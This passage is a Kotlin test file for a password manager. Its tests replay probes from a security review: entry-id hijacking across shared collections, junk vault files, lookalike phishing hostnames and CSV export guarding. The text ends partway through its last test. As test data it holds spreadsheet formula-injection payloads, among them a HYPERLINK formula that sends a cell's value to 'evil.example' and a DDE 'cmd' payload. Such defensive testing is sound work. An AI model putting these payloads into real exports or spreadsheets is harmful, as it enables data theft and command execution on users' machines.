package com.eumeter.keys.core

import com.eumeter.keys.core.protect.BackupLayout
import com.eumeter.keys.core.protect.DirStore
import com.eumeter.keys.core.protect.ProtectKeys
import com.eumeter.keys.core.protect.Protector
import com.eumeter.keys.core.seal.RecordKey
import com.eumeter.keys.core.seal.SealedFile
import com.eumeter.keys.core.seal.SealedFolder
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.Base64
import java.util.concurrent.TimeUnit

/**
 * THE SIXTH HOSTILE READ (2026-12-25, docs/EUSAFE.md §14.48), the first to examine the core. Each of its probes
 * is kept here as a test, with made-up people (Ada, Ben) and made-up files. Every test fails with its fix
 * taken out; which, is said at each.
 */
class SixthReaderTest {
    @get:Rule val tmp = TemporaryFolder()

    private var now = 1_800_000_000_000L
    private var seeds = 1L
    private var devs = 0
    private val room by lazy { tmp.newFolder("room") }
    private val bound = HashSet<String>()

    private fun entropy(who: Int) = ByteArray(32) { (it * 31 + who * 7 + 1).toByte() }

    private inner class Dev(val who: Int, val folder: File) {
        val id = "%016x".format(0xd0000000L + devs++)
        val local: File = tmp.newFolder()
        val keys get() = VaultKeys.of(entropy(who))
        var s: VaultSession = open()
        fun open(): VaultSession = VaultSession(keys, id, FileFolder(local), FileFolder(folder), { now += 7; now }, Hard.Seeded(seeds++)).also {
            it.shareFolders = listOf(ShareDirs(room, only = { bound }))
            it.refresh(); s = it
        }
        fun sync() = s.refresh()
    }

    private fun login(title: String, pw: String = "pw-$title") = EntryDraft(title = title, user = "me", password = pw, urls = listOf("https://$title.example.com"))
    private val ADA = 1; private val BEN = 2

    /** Ada and Ben, each knowing the other; Ada's collection A with Ben in it and one entry Ada moved there. */
    private inner class Scene {
        val a = Dev(ADA, tmp.newFolder()); val b = Dev(BEN, tmp.newFolder())
        val ben: Person; val ada: Person
        val cidA: String; val sid: String
        init {
            a.s.setMyName("Ada"); b.s.setMyName("Ben")
            ben = PersonCode.parse(b.s.myCode())!!; ada = PersonCode.parse(a.s.myCode())!!
            a.s.addPerson(ben, "words"); b.s.addPerson(ada, "words")
            cidA = a.s.createShare("Household")
            sid = a.s.moveToShare(a.s.save(null, login("router", "old-pw")), cidA)
            a.s.changeShare(cidA, add = listOf(ben))
            bound += cidA
            a.sync(); b.sync(); b.s.acceptShare(cidA); b.sync()
        }
        /** A collection of Ben's that Ada joined, whose id sorts before A's ([first]) or after it. */
        fun bens(first: Boolean): String {
            repeat(64) {
                val c = b.s.createShare("Ben's")
                if ((c < cidA) == first) {
                    b.s.changeShare(c, add = listOf(ada)); bound += c
                    b.sync(); a.sync(); a.s.acceptShare(c); a.sync()
                    return c
                }
            }
            fail("no collection id on that side of A's in 64 tries"); error("")
        }
    }

    // ---- 1: an entry is (place, id) ------------------------------------------------------------------------------

    /**
     * The reader's `read6_shadow`: Ben, removed from A, writes A's entry id into his own B. Whichever way the two
     * collections' ids sort, Ada still sees A's entry, what she saves next stays in A, Ben reads none of it, and
     * she is told. (Without [VaultSession.placeShared]: with B's id first, B's entry stands in A's place and the
     * new password is sealed into B.)
     */
    @Test fun aRemovedMemberCannotStandAnEntryInFrontOfAnothersWhicheverWayTheIdsSort() {
        for (first in listOf(true, false)) {
            val t = Scene()
            val cidB = t.bens(first)
            t.a.s.changeShare(t.cidA, remove = setOf(t.ben.eKey)); t.a.sync(); t.b.sync()
            // Ben knows A's ids for good, and writes one into B
            t.b.s.shares.save(cidB, t.sid, login("router", "bens-own"), false, null, null)
            t.b.sync(); t.a.sync()
            val st = t.a.s.state
            assertEquals("one entry of that id, B first=$first", 1, st.entries.count { it.uid == t.sid })
            assertEquals("it is A's", t.cidA, st.entry(t.sid)!!.share)
            assertEquals("old-pw", st.entry(t.sid)!!.current.password)
            assertTrue("and it is said", st.hidden.single().let { h -> h.why == HiddenEntries.Why.CLAIMED && "Ben's" in h.said && "Household" in h.said && "stand in" in h.whatToDo })
            // the very thing one does after removing someone
            t.a.s.save(t.sid, login("router", "NEW-after-removal"), openedIn = t.cidA)
            t.a.sync(); t.b.sync()
            assertEquals("NEW-after-removal", t.a.s.state.entry(t.sid)!!.current.password)
            assertEquals(t.cidA, t.a.s.state.entry(t.sid)!!.share)
            val bensB = t.b.s.shares.views[cidB]!!
            assertTrue("B holds only what Ben wrote", bensB.entries.single { it.uid == t.sid }.versions.all { it.password == "bens-own" })
            assertTrue("and Ben's copy of A never got it", t.b.s.shares.views[t.cidA]?.entries.orEmpty().flatMap { it.versions }.none { it.password == "NEW-after-removal" })
            assertEquals("no id twice in what is shown", st.entries.size, st.entries.map { it.uid }.toSet().size)
        }
    }

    /**
     * Where the vault has no word of its own for an id, no order decides: NEITHER collection's entry is shown,
     * filled or written to, whichever was joined first, and both are named. (A collection joined long ago can be
     * given the id of an entry made yesterday, so "joined first" is the attacker's to arrange.)
     */
    @Test fun whereTheVaultHasNoWordNeitherIsShownAndNothingIsWrittenToEither() {
        val t = Scene()
        // an entry BEN moved into A: Ada's vault has no line that says where it belongs
        val bens = t.b.s.moveToShare(t.b.s.save(null, login("printer", "p1")), t.cidA)
        t.b.sync(); t.a.sync()
        assertEquals(t.cidA, t.a.s.state.entry(bens)!!.share)
        val cidB = t.bens(first = true)
        t.b.s.shares.save(cidB, bens, login("printer", "shadow"), false, null, null)
        t.b.sync(); t.a.sync()
        val st = t.a.s.state
        assertNull("neither is shown", st.entry(bens))
        assertTrue(st.logins.none { it.current.title == "printer" })
        assertTrue("both are named", st.hidden.single().let { h -> "Ben's" in h.said && "Household" in h.said && "Neither is shown" in h.whatToDo })
        // a save for the place it was opened in is refused; nothing lands anywhere
        val before = t.a.local.walkTopDown().filter { it.isFile }.associate { it.path to it.readText() }
        try { t.a.s.save(bens, login("printer", "typed-by-ada"), openedIn = t.cidA); fail("saved") } catch (e: VaultSession.MovedSinceOpened) {
            assertTrue(e.message, e.message!!.contains("Nothing was saved"))
        }
        assertEquals(before, t.a.local.walkTopDown().filter { it.isFile }.associate { it.path to it.readText() })
        // leaving the one she trusts less brings the other back
        t.a.s.leaveShare(cidB)
        assertEquals(t.cidA, t.a.s.state.entry(bens)!!.share)
        assertEquals("p1", t.a.s.state.entry(bens)!!.current.password)
        assertTrue("shown, and not trusted before she says so (§14.54)", bens in t.a.s.state.unsure)
    }

    /**
     * A VAULT WRITTEN BY A RELEASED BUILD (2026-12-23, 23.2): its "moved" line names no collection. Nothing of it
     * becomes unreadable: the shared entry is shown, its earlier history is found, it is taken back under its old
     * id. Only where a second collection claims the id does the missing word matter, and then neither is shown.
     */
    @Test fun aVaultOfAReleasedBuildReadsAsBeforeAndItsMovedLineStillFindsItsEntry() {
        val t = Scene()
        // as the released moveToShare wrote it: into the collection under a new id, then the vault's line with "moved" alone
        val uid = t.a.s.save(null, login("nas", "n1"))
        val h = t.a.s.state.entry(uid)!!
        val moved = "0123456789abcdef0123456789abcdef"
        t.a.s.shares.save(t.cidA, moved, EntryDraft.of(h.current), false, null, null)
        val json = Edits.next(h.current, uid, t.a.id, (t.a.s.state.maxSeq[t.a.id] ?: 0L) + 1, now + 1, null, true).put("moved", moved)
        FileFolder(t.a.local).appendVault(Layout.ownFile(t.a.id), Seal.seal(t.a.keys, json.toString().toByteArray(), Hard.Seeded(77)))
        t.a.open()
        val st = t.a.s.state
        val shared = st.entry(moved)!!
        assertEquals(t.cidA, shared.share)
        assertEquals("its earlier life is found", uid, st.before(shared)!!.uid)
        assertTrue("not under Deleted", st.binShown.none { it.uid == uid })
        assertTrue(st.problems.toString(), st.problems.isEmpty())
        // a second collection claims it: the old line cannot say which, but Ada's own signature in the first can (§14.51)
        val cidB = t.bens(first = true)
        t.b.sync()
        t.b.s.shares.save(cidB, moved, login("nas", "shadow"), false, null, null)
        t.b.sync(); t.a.sync()
        assertEquals(t.cidA, t.a.s.state.entry(moved)!!.share); assertEquals("n1", t.a.s.state.entry(moved)!!.current.password)
        assertEquals(HiddenEntries.Why.CLAIMED, t.a.s.state.hidden.single().why)
        t.a.s.leaveShare(cidB)
        // and it comes back to the vault under the id it always had
        assertEquals(uid, t.a.s.moveToVault(moved))
        assertEquals("n1", t.a.s.state.entry(uid)!!.current.password)
        assertNull(t.a.s.state.entry(uid)!!.share)
    }

    /** What [VaultSession.moveToShare] writes from now on names the collection, in a word older builds pass over. */
    @Test fun theVaultsMovedLineNamesItsCollectionAndAnOlderReaderLosesNothing() {
        val t = Scene()
        val line = t.a.s.state.bin.single { it.current.json.optString("moved") == t.sid }.current
        assertEquals("${t.cidA}:${t.sid}", line.json.getString("to"))
        assertEquals("the format's number is as it was", EntryVersion.FORMAT, line.json.getInt("v"))
        // the next version of that entry does not carry the word on
        t.a.s.undelete(line.uid)
        assertFalse(t.a.s.state.entry(line.uid)!!.current.json.has("to"))
    }

    /** A collection's entry under the id of one of the vault's own is not shown (as before) and is now SAID. */
    @Test fun aCollectionsEntryUnderAVaultIdIsRefusedAndSaid() {
        val t = Scene()
        val mine = t.a.s.save(null, login("bank", "mine"))
        t.b.s.shares.save(t.cidA, mine, login("bank", "bens"), false, null, null)
        t.b.sync(); t.a.sync()
        val st = t.a.s.state
        assertNull(st.entry(mine)!!.share); assertEquals("mine", st.entry(mine)!!.current.password)
        assertEquals(1, st.entries.count { it.uid == mine })
        assertTrue(st.hidden.single().let { h -> h.why == HiddenEntries.Why.VAULT && "Household" in h.said && "your own vault" in h.said && h.titles == listOf("bank") })
        t.a.s.save(mine, login("bank", "mine-2"), openedIn = VaultSession.VAULT)
        assertTrue(t.a.s.shares.views[t.cidA]!!.entries.single { it.uid == mine }.versions.none { it.password == "mine-2" })
    }

    /** A save says where its entry was opened, and lands there or nowhere. */
    @Test fun aSaveLandsWhereItsEntryWasOpenedOrNowhere() {
        val t = Scene()
        val own = t.a.s.save(null, login("own"))
        // opened in the vault, opened in the collection: each saves to its own
        t.a.s.save(own, login("own", "2"), openedIn = VaultSession.VAULT)
        t.a.s.save(t.sid, login("router", "2"), openedIn = t.cidA)
        assertEquals("2", t.a.s.state.entry(own)!!.current.password); assertEquals("2", t.a.s.state.entry(t.sid)!!.current.password)
        // said to be somewhere it is not: refused
        for ((uid, place) in listOf(own to t.cidA, t.sid to VaultSession.VAULT, t.sid to "f".repeat(32))) {
            try { t.a.s.save(uid, login("x", "wrong-place"), openedIn = place); fail("saved $uid as of $place") } catch (_: VaultSession.MovedSinceOpened) {}
        }
        assertTrue(t.a.s.state.entries.flatMap { it.versions }.none { it.password == "wrong-place" })
        // an old version put back goes to its entry's own place
        t.a.s.restore(t.a.s.state.entry(t.sid)!!.versions.first(), t.cidA)
        try { t.a.s.restore(t.a.s.state.entry(t.sid)!!.versions.first(), VaultSession.VAULT); fail("restored into the vault") } catch (_: VaultSession.MovedSinceOpened) {}
        // every caller with an entry in hand says its place: the editor, the fill sheets, the history page
        fun src(p: String) = File("..", p).readText()
        assertTrue(src("eusafe-ui/kotlin/com/eumeter/keys/ui/VaultScreens.kt").contains("model.restore(v, h.place)"))
        assertTrue(Regex("model\\.save\\(uid, .*, openedIn\\) \\{ close\\(it\\) \\}").containsMatchIn(src("eusafe-ui/kotlin/com/eumeter/keys/ui/VaultScreens.kt")))
        val fill = src("eusafe/src/main/kotlin/com/eumeter/keys/fill/FillActivity.kt")
        for (l in fill.lines().filter { Regex("\\b(s|m)\\.save\\(").containsMatchIn(it) && !it.contains("Forms.save") && !it.contains("Made.save") })
            assertTrue("a save on a fill sheet that does not say where: $l", l.contains("openedIn") || l.contains(".place)"))
    }

    /**
     * The sibling in [VaultSession.planImport]: eusafe's own export names a shared entry by its id. Such an item
     * is never passed over without a word, and never written under the collection's id: the same as the shared
     * entry it is a twin, different it comes in beside it under an id of its own.
     */
    @Test fun aFileNeverWritesUnderAnIdACollectionHoldsNorIsPassedOverForIt() {
        val t = Scene()
        fun item(pw: String) = Import.Item(Export.KEY_PREFIX + t.sid, login("router", pw), category = "Login")
        val same = t.a.s.planImport(listOf(item("old-pw"))).single()
        assertEquals(VaultSession.Doing.TWIN, same.doing)
        val other = t.a.s.planImport(listOf(item("what-the-file-says"))).single()
        assertNotEquals(t.sid, other.uid)
        assertTrue(other.doing.toString(), other.doing == VaultSession.Doing.BESIDE || other.doing == VaultSession.Doing.NEW)
        t.a.s.importItems(listOf(item("what-the-file-says")), from = "eusafe", strangers = true)
        val st = t.a.s.state
        assertEquals("the collection's entry is as it was", "old-pw", st.entry(t.sid)!!.current.password)
        assertEquals(t.cidA, st.entry(t.sid)!!.share)
        assertTrue(st.own.any { it.current.password == "what-the-file-says" && it.uid != t.sid })
        assertTrue(st.problems.toString(), st.problems.isEmpty())
    }

    /** Recover.java prints every place's entries under that place, and says where one id stands in two. */
    @Test fun theRecoveryProgramReadsEveryNewestFeatureAndSaysWhereAnIdStandsTwice() {
        val t = Scene()
        val cidB = t.bens(first = true)
        t.a.s.changeShare(t.cidA, remove = setOf(t.ben.eKey)); t.a.sync(); t.b.sync()
        t.b.s.shares.save(cidB, t.sid, login("router", "bens-own"), false, null, null)
        t.b.sync(); t.a.sync()
        // everything the newest eusafe writes: a passkey, a kept file, a guarded export brought back, the moved line with its collection
        val shop = t.a.s.save(null, login("shop", "shop-pw"))
        t.a.s.addPasskey(shop, Passkeys.make("shop.example.com", "Shop", byteArrayOf(7), "anna", "", true, true, now, Hard.Seeded(1)).passkey)
        t.a.s.addFile(shop, "note.txt", "kept with the entry".byteInputStream())
        t.a.s.importItems(Import.csv(Export.csv(listOf(EntryVersion(JSONObject().put("uid", "x").put("title", "=cmd").put("password", "-dash").put("kind", "login"), "")))).items, from = "eusafe")
        t.a.s.save(t.sid, login("router", "NEW-after-removal"), openedIn = t.cidA)
        t.a.sync()
        val r = recover(t.a.folder, Phrase(entropy(ADA)).words().joinToString(" "))
        assertEquals(r.err, 0, r.code)
        assertTrue(r.out, r.out.contains("password: shop-pw") && r.out.contains("passkey: for shop.example.com") && r.out.contains("note.txt"))
        assertTrue(r.out.contains("## =cmd") && r.out.contains("password: -dash"))
        val inA = r.out.substringAfter("=== Shared collection: Household").substringBefore("=== ")
        assertTrue(r.out, inA.contains("password: NEW-after-removal"))
        val inB = r.out.substringAfter("=== Shared collection: Ben's").substringBefore("=== ")
        assertTrue(inB.contains("password: bens-own") && !inB.contains("NEW-after-removal"))
        val met = r.out.substringAfter("=== The same id in more than one place ===")
        assertTrue(r.out, met.contains("id ${t.sid} is in the shared collection Ben's [$cidB]") && met.contains("the shared collection Household [${t.cidA}]"))
        // the words are asked for without showing them where a terminal allows it, and it says so where it cannot
        val src = File("recovery/Recover.java").readText()
        assertTrue(src.contains("c.readPassword()") && src.contains("THEY WILL SHOW AS YOU TYPE"))
        assertFalse("never read with the console's echoing readLine", src.contains("c.readLine()"))
    }

    private class Run(val code: Int, val out: String, val err: String)
    private fun recover(folder: File, typed: String): Run {
        val java = File(System.getProperty("java.home"), "bin/java").path
        val home = tmp.newFolder()
        val p = ProcessBuilder(listOf(java, File("recovery/Recover.java").absolutePath, folder.absolutePath)).directory(home).also { it.environment().clear(); it.environment()["HOME"] = home.path }.start()
        p.outputStream.use { it.write((typed + "\n").toByteArray()) }
        val out = p.inputStream.bufferedReader().readText(); val err = p.errorStream.bufferedReader().readText()
        assertTrue("Recover.java timed out", p.waitFor(120, TimeUnit.SECONDS))
        return Run(p.exitValue(), out, err)
    }

    // ---- 3: lines that are not lines ---------------------------------------------------------------------------

    private fun junk(keys: VaultKeys, n: Int, seed: Long): String {
        val r = Hard.rng(seed); val b = ByteArray(60)
        return buildString(n * 110) { repeat(n) { r.nextBytes(b); append("EL1 ").append(keys.keyId).append(' ').append(Base64.getEncoder().encodeToString(b)).append('\n') } }
    }

    /**
     * The reader's `read6_junk`: three files of 28,000 lines in all that name this vault's key id and open
     * nowhere. They are not copied to the device, not put back when the carrier takes them away, said in one
     * sentence, and a look at the folder stays quick. (Without the fix: copied, 5 s at every look on this
     * machine, three problems for ever, and written back into the folder after being deleted there.)
     */
    @Test fun filesThatOpenNowhereAreNotCopiedNotPutBackAndCostNoTime() {
        val a = Dev(ADA, tmp.newFolder())
        a.s.save(null, login("kept"))
        val names = listOf("aaaaaaaaaaaaaaa1.eulock", "aaaaaaaaaaaaaaa2.eulock", "aaaaaaaaaaaaaaa3.eulock")
        val sizes = listOf(4_000, 12_000, 12_000)
        val f = FileFolder(a.folder)
        names.forEachIndexed { i, n -> f.writeVault(n, junk(a.keys, sizes[i], 100L + i)) }
        val t0 = System.nanoTime(); a.sync(); val first = (System.nanoTime() - t0) / 1_000_000
        val t1 = System.nanoTime(); a.sync(); val again = (System.nanoTime() - t1) / 1_000_000
        assertTrue("the first look took $first ms", first < 2_500)
        assertTrue("a later look took $again ms", again < 1_000)
        assertTrue("none is in this device's copy", FileFolder(a.local).vaultFiles().none { it in names })
        assertEquals(1, a.s.state.problems.size)
        assertTrue(a.s.state.problems.single(), names.all { it in a.s.state.problems.single() } && "no line this vault's words open" in a.s.state.problems.single())
        assertEquals(1, a.s.state.kept.size)
        // the carrier takes them away: they stay away, and nothing more is said
        names.forEach { File(File(a.folder, Layout.VAULT), it).delete() }
        a.sync()
        assertTrue(f.vaultFiles().none { it in names })
        assertTrue(a.s.state.problems.isEmpty())
    }

    /** A device that copied such files under an earlier eusafe is rid of them at its next look, and does not put them back. */
    @Test fun aCopyAnEarlierEusafeTookOfSuchAFileIsRemoved() {
        val a = Dev(ADA, tmp.newFolder())
        a.s.save(null, login("kept"))
        val name = "bbbbbbbbbbbbbbb1.eulock"
        FileFolder(a.local).writeVault(name, junk(a.keys, 50, 7))
        a.sync()
        assertFalse(name in FileFolder(a.local).vaultFiles())
        assertFalse("and it is not put into the folder", name in FileFolder(a.folder).vaultFiles())
        assertEquals(1, a.s.state.kept.size)
    }

    /** Another device's real file is taken as ever, damaged lines and all; and its cut-off lines are found in one pass. */
    @Test fun aRealFileWithManyDamagedLinesIsStillReadAndTheCutOffCheckIsLinear() {
        val a = Dev(ADA, tmp.newFolder()); val b = Dev(ADA, a.folder)
        val uid = b.s.save(null, login("from-b"))
        val theirs = File(File(a.folder, Layout.VAULT), Layout.ownFile(b.id))
        val real = theirs.readText()
        // (a cut-off copy of the real line, and 28,000 lines that open nowhere, in a file that also holds a real line)
        theirs.writeText(real.trim().dropLast(20) + "\n" + real + junk(a.keys, 28_000, 9))
        val t0 = System.nanoTime(); a.sync(); val ms = (System.nanoTime() - t0) / 1_000_000
        assertEquals("from-b", a.s.state.entry(uid)!!.current.title)
        assertTrue("the look took $ms ms", ms < 4_000)
        val mine = FileFolder(a.local).readVault(Layout.ownFile(b.id))!!
        assertFalse("the cut-off beginning of a line that is there whole is not kept", mine.lineSequence().any { it == real.trim().dropLast(20) })
        assertEquals("of 28,000 lines that open nowhere none is carried along (§14.51)", 1, mine.lineSequence().count { it.isNotBlank() })
    }

    /** A ceiling on what does not open in another device's file, said plainly when met; what opens before it is taken (§14.51: it was "left unread"). */
    @Test fun aFilePastTheCeilingIsReadNoFurtherAndSaid() {
        val a = Dev(ADA, tmp.newFolder()); val b = Dev(ADA, a.folder)
        b.s.save(null, login("from-b"))
        val name = "cccccccccccccccc.eulock"
        val real = Seal.seal(a.keys, Edits.next(null, "e".repeat(32), "cccccccccccccccc", 1, now, login("from-c"), false).toString().toByteArray(), Hard.Seeded(3)) + "\n"
        File(File(a.folder, Layout.VAULT), name).writeText(real + "x\n".repeat(Layout.MAX_FILE_LINES + 1))
        a.sync()
        assertEquals(real, FileFolder(a.local).readVault(name))
        assertTrue(a.s.state.problems.toString(), a.s.state.problems.any { name in it && "do not open" in it })
        assertEquals("what is not past it is read as ever", 2, a.s.state.kept.size)
        // by size: nothing past the ceiling is held
        val big = "dddddddddddddddd.eulock"
        java.io.RandomAccessFile(File(File(a.folder, Layout.VAULT), big), "rw").use { it.setLength(3 * Layout.MAX_FILE_BYTES) }
        a.sync()
        assertFalse(big in FileFolder(a.local).vaultFiles())
        assertTrue(a.s.state.problems.toString(), a.s.state.problems.any { big in it && "no line this vault's words open" in it })
    }

    /** The sibling in shared/<cid>/: a file with no line of the collection is not copied, and a copy of one is not put back. */
    @Test fun inACollectionAFileWithNoLineOfItIsNotCopiedAndIsNeverPutBack() {
        val t = Scene()
        val dir = File(room, t.cidA)
        val junkName = "eeeeeeeeeeeeeeee.eushare"
        val r = Hard.rng(3); val b = ByteArray(120)
        File(dir, junkName).writeText(buildString { repeat(5_000) { r.nextBytes(b); append("ESL1 ${t.cidA} ${"0".repeat(16)} ${Base64.getEncoder().encodeToString(b)}\n") } })
        t.a.sync(); t.a.sync()
        assertFalse(junkName in FileFolder(t.a.local).shareFiles(t.cidA))
        assertEquals("old-pw", t.a.s.state.entry(t.sid)!!.current.password)
        assertTrue("it is said to a member: " + t.a.s.state.problems, t.a.s.state.problems.any { "${t.cidA}/$junkName" in it && "under a key this device does not have" in it && "deleted" !in it })
        // someone who was never in the collection and has its files copies none of them, and is told nothing
        val cy = Dev(3, tmp.newFolder()); cy.sync(); cy.sync()
        assertTrue(FileFolder(cy.local).shareFiles(t.cidA).isEmpty())
        assertNull(cy.s.shares.views[t.cidA]); assertTrue(cy.s.state.problems.toString(), cy.s.state.problems.isEmpty())
        // the day she is added, in one look: every member's file comes, the junk still does not
        cy.s.setMyName("Cy"); val cyP = PersonCode.parse(cy.s.myCode())!!
        t.a.s.addPerson(cyP, "words"); t.a.s.changeShare(t.cidA, add = listOf(cyP)); t.a.sync(); cy.sync()
        assertEquals(setOf(Sharing.ownFile(t.a.id), Sharing.ownFile(t.b.id)).filter { File(dir, it).isFile }.toSet(), FileFolder(cy.local).shareFiles(t.cidA).toSet())
        assertTrue(cy.s.state.offered.any { it.cid == t.cidA })
        // a copy an earlier eusafe took, in a folder that lacks it: not put back
        val had = "ffffffffffffffff.eushare"
        FileFolder(t.a.local).writeShare(t.cidA, had, File(dir, junkName).readText().lineSequence().take(20).joinToString("\n", postfix = "\n"))
        t.a.sync()
        assertFalse(File(dir, had).exists())
        // a real member's file that the folder lost IS put back, as ever
        val bens = Sharing.ownFile(t.b.id)
        t.b.s.save(t.sid, login("router", "by-ben")); t.b.sync(); t.a.sync()
        assertTrue(File(dir, bens).delete())
        t.a.sync()
        assertTrue(File(dir, bens).isFile)
        // and one past the ceiling is left unread, and said
        val big = "9999999999999999.eushare"
        java.io.RandomAccessFile(File(dir, big), "rw").use { it.setLength(Layout.MAX_FILE_BYTES + 1) }
        t.a.sync()
        assertTrue(t.a.s.state.problems.toString(), t.a.s.state.problems.any { big in it && "no line of its collection" in it })
        assertEquals("by-ben", t.a.s.state.entry(t.sid)!!.current.password)
    }

    /** The sibling in the sealed backups: a list or a piece past its ceiling is not read into memory, and too many lists are said. */
    @Test fun aBackupListOrPiecePastItsCeilingIsNotRead() {
        val keys = ProtectKeys.of(Phrase(ByteArray(32) { it.toByte() }))
        val root = tmp.newFolder("store")
        val read = ArrayList<String>()
        val store = object : com.eumeter.keys.core.protect.BackupStore by DirStore(root) {
            override fun read(path: String): ByteArray? { read += path; return DirStore(root).read(path) }
        }
        val p = Protector(keys)
        val out = p.backup("eumeter", "dev1", "Phone", "the record".repeat(40_000).byteInputStream(), listOf(store), zone = java.time.ZoneOffset.UTC)
        assertTrue(out.results.single().error, out.results.single().error == null)
        val lists = File(root, BackupLayout.versions("eumeter", "dev1"))
        val bigList = File(lists, "29990101T000000Z" + BackupLayout.VERSION_EXT)
        java.io.RandomAccessFile(bigList, "rw").use { it.setLength(Protector.MAX_LIST_BYTES + 1) }
        read.clear()
        val l = p.versions(store, "eumeter")
        assertEquals(1, l.versions.size)
        assertTrue(l.problems.toString(), l.problems.any { bigList.name in it && "larger than a backup list ever is" in it })
        assertTrue("never read", read.none { it.endsWith(bigList.name) })
        bigList.delete()
        // a piece made larger than a piece ever is: refused before it is read
        val v = l.versions.single()
        val piece = File(root, BackupLayout.chunks("eumeter", "dev1")).listFiles()!!.first { it.name == BackupLayout.chunkFile(v.chunks.first().first) }
        java.io.RandomAccessFile(piece, "rw").use { it.setLength(Protector.MAX_PIECE_BYTES + 1) }
        read.clear()
        try { p.restore(store, v, java.io.ByteArrayOutputStream()); fail("restored") } catch (e: java.io.IOException) { assertTrue(e.message, e.message!!.contains("larger than a piece ever is")) }
        assertTrue(read.none { it.endsWith(piece.name) })
        // more lists than eusafe looks at: said, the newest read
        repeat(Protector.MAX_LISTS + 5) { File(lists, "1999%04d".format(it) + BackupLayout.VERSION_EXT).writeText("x") }
        val many = p.versions(store, "eumeter")
        assertTrue(many.problems.first(), many.problems.any { "more than eusafe looks at" in it })
        assertEquals(1, many.versions.size)
    }

    // ---- 5: a host the suffix list will not judge ------------------------------------------------------------------

    /**
     * The reader's `read6_site`: an underscore, a letter of another script, a label of more than 63 characters.
     * The suffix list judges none of them, and each was shown whole from its beginning. A site is reckoned by
     * labels whatever their letters, for SHOWING only; no login is offered by it ([Psl.registrable] stays strict).
     */
    @Test fun aHostTheSuffixListWillNotJudgeIsStillShownByItsEnd() {
        val hosts = listOf(
            "accounts.tidebank.example.sign_in.evil.example",
            "accounts.tidebank.example.sign-in.secure." + "a".repeat(70) + ".evil.example",
            "accounts.tidebank.example.s\u00e9cure." + "b".repeat(40) + "." + "c".repeat(40) + ".evil.example",
        )
        for (h in hosts) {
            assertEquals(h, Import.hostOf("http://$h/login"))
            assertNull("the strict reckoning is as it was: nothing is matched by it", Psl.registrable(h))
            assertEquals("evil.example", Shown.site(h))
            val shown = Shown.hostShown(h, 40)
            assertTrue(shown, shown.endsWith("\u2026.evil.example") || shown == h)
            assertTrue("never more of it than was asked, but for the site: $shown", shown.codePointCount(0, shown.length) <= maxOf(40, h.length.coerceAtMost(40)))
        }
        // by the list's own rules where the labels allow: a two-label suffix is still the suffix
        assertEquals("evil.co.uk", Shown.site("accounts.tide_bank.evil.co.uk"))
        // one name with nothing before it stays itself; a number address too
        assertEquals("my_nas", Shown.site("my_nas")); assertEquals("192.168.1.10", Shown.site("192.168.1.10"))
        // and nothing changes for a host that is a name
        assertEquals("evil.example", Shown.site("accounts.tidebank.example.evil.example"))
        // the phone's sheets take the site and the host from these two functions and nowhere else
        val offers = File("..", "eusafe/src/main/kotlin/com/eumeter/keys/fill/FillOffers.kt").readText()
        assertTrue(offers.contains("Shown.site(host)") && !offers.contains("Psl.registrable("))
    }

    // ---- 6: a cell a spreadsheet would run ----------------------------------------------------------------------

    private fun version(title: String, user: String, pw: String, notes: String = "", fields: List<Pair<String, String>> = emptyList(), tags: List<String> = emptyList()) =
        EntryVersion(JSONObject().put("uid", "u").put("kind", "login").put("title", title).put("user", user).put("password", pw).put("notes", notes)
            .put("tags", org.json.JSONArray(tags))
            .put("fields", org.json.JSONArray(fields.map { JSONObject().put("name", it.first).put("value", it.second).put("hidden", false) })), "")

    /**
     * The reader's `read6_csv`: no cell of the plain export begins with a sign a spreadsheet runs, and eusafe's
     * own import gives back exactly what was kept, apostrophes of the person's own included.
     */
    @Test fun thePlainExportWritesNoFormulaAndComesBackExactly() {
        val entries = listOf(
            version("=HYPERLINK(\"http://evil.example/?p=\"&D3,\"Open\")", "", "pw1", notes = "+cmd|' /C calc'!A0"),
            version("@SUM(1+1)", "-user", "-starts-with-a-dash", fields = listOf("=field" to "\tafter a tab", "plain" to "'=looks guarded already")),
            version("'quoted by the person", "'", "''two", notes = "\rreturn first", tags = listOf("=tag")),
            version("ordinary", "anna", "pw4", notes = "nothing to guard"),
        )
        val text = Export.csv(entries)
        val rows = Import.parseCsv(text)
        for (row in rows) for (cell in row) assertFalse("a cell a spreadsheet would run: $cell", cell.isNotEmpty() && cell[0] in "=+-@\t\r")
        assertEquals(Export.MARK_GUARDED, rows.first().last())
        assertEquals(listOf("yes", "yes", "yes", ""), rows.drop(1).map { it.last() })
        val back = Import.csv(text).items.map { it.draft }
        assertEquals(entries.map { it.title }, back.map { it.title })
        assertEquals(entries.map { it.user }, back.map { it.user })
        assertEquals(entries.map { it.password }, back.map { it.password })
        assertEquals(entries.map { it.notes.trim('\r') }, back.map { it.notes.trim('\r') })
        assertEquals(listOf("=field" to "\tafter a tab", "plain" to "'=looks guarded already"), back[1].fields.map { it.name to it.value })
        assertEquals(listOf("=tag"), Import.csv(text).items[2].marks!!.tags)
        assertTrue("the column is eusafe's own, never a field", back.none { d -> d.fields.any { it.name == Export.MARK_GUARDED } })
        // nothing to guard: the file is as it always was, and an export of an earlier eusafe is read as it always was
        val plain = Export.csv(listOf(entries[3], version("'=kept as typed", "u", "'-pw")))
        assertFalse(plain.contains(Export.MARK_GUARDED))
        assertEquals(listOf("pw4", "'-pw"), Import.csv(plain).items.map { it.draft.password })
        assertEquals("'=kept as typed", Import.csv(plain).items[1].draft.title)
        // the screen that offers the plain export says so
        assertTrue(File("..", "eusafe-ui/kotlin/com/eumeter/keys/ui/Settings.kt").readText().contains("eusafe guarded"))
    }

    // ---- 7: a sealed file is sealed under its name ----------------------------------------------------------------

    /** Two sealed files of one record cannot be put under each other's names. */
    @Test fun aSealedFilePutUnderAnotherNameDoesNotOpen() {
        val key = RecordKey.record(ByteArray(32) { 5 })
        val dir = tmp.newFolder("rec")
        val f = SealedFolder(dir, key)
        f.writeText("data.json", "{\"today\":1}"); f.writeText("notes.json", "{\"yesterday\":1}")
        assertEquals("{\"today\":1}", f.readText("data.json"))
        val a = File(dir, SealedFile.sealedName("data.json")); val b = File(dir, SealedFile.sealedName("notes.json"))
        val swap = a.readBytes(); a.writeBytes(b.readBytes()); b.writeBytes(swap)
